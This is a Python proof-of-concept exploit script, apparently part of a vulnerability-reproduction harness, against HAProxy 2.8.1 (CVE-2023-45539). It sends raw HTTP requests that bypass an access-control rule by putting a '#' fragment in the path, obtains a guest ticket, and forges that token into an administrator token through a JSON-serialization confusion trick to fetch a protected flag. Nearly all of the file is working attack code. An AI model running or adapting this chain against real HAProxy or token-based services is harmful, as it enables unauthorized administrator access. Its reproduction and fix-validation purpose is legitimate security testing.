"""Variant (class: HAProxy ACL bypass, CWE-436) - the fragment content is irrelevant.

Same chain as the PoC, but the ACL-bypassing fragment carries arbitrary content
(``/api/v1/get_ticket#/anything?x=1``) instead of a bare ``#``. HAProxy 2.8.1 still forwards the
request to the backend, so the guest ticket is issued and the token is reforged to administrator as
before. This proves the bypass is a property of how ``#`` is parsed, not of any particular suffix
string: a naive "fix" that denies one literal bypass path (e.g. ``/api/v1/get_ticket#``) is evaded
by any other fragment. Only upgrading HAProxy past CVE-2023-45539 (the reference fix) closes it.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the last
stdout line + exit code; the flag is never printed).
"""
import base64
import json
import os
import socket
import sys
import urllib.parse

flag = os.environ["ARES_RUN_FLAG"]
parts = urllib.parse.urlsplit(sys.argv[1])
HOST = parts.hostname or "127.0.0.1"
PORT = parts.port or 80

# Non-empty fragment: the suffix after '#' is ignored by the backend but still bypasses the ACL.
TICKET_TARGET = "/api/v1/get_ticket#/anything?x=1"


def b64url_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def raw_http(target: str, headers=None) -> str:
    lines = [f"GET {target} HTTP/1.1", f"Host: {HOST}:{PORT}", "Connection: close"]
    lines += [f"{k}: {v}" for k, v in (headers or {}).items()]
    req = ("\r\n".join(lines) + "\r\n\r\n").encode()
    with socket.create_connection((HOST, PORT), timeout=20) as s:
        s.sendall(req)
        buf = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
    text = buf.decode("utf-8", "replace")
    return text.split("\r\n\r\n", 1)[1] if "\r\n\r\n" in text else text


def forge_admin(token: str) -> str:
    header, payload, signature = token.split(".")
    claims = json.loads(b64url_decode(payload))
    claims["role"] = "administrator"
    fake = b64url_encode(json.dumps(claims, separators=(",", ":")).encode())
    return ('{" ' + header + "." + fake + '.":"","protected":"' + header
            + '", "payload":"' + payload + '","signature":"' + signature + '"}')


try:
    body = raw_http(TICKET_TARGET)
    token = next(v for v in json.loads(body[body.index("{"):body.rindex("}") + 1]).values() if v)
    admin = forge_admin(token)
    flag_body = raw_http("/api/v1/flag", {"Authorization": admin})
except (OSError, socket.timeout):
    print("inconclusive")
    sys.exit(2)
except Exception:  # noqa: BLE001
    print("not_reproduced")
    sys.exit(1)

if flag in flag_body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
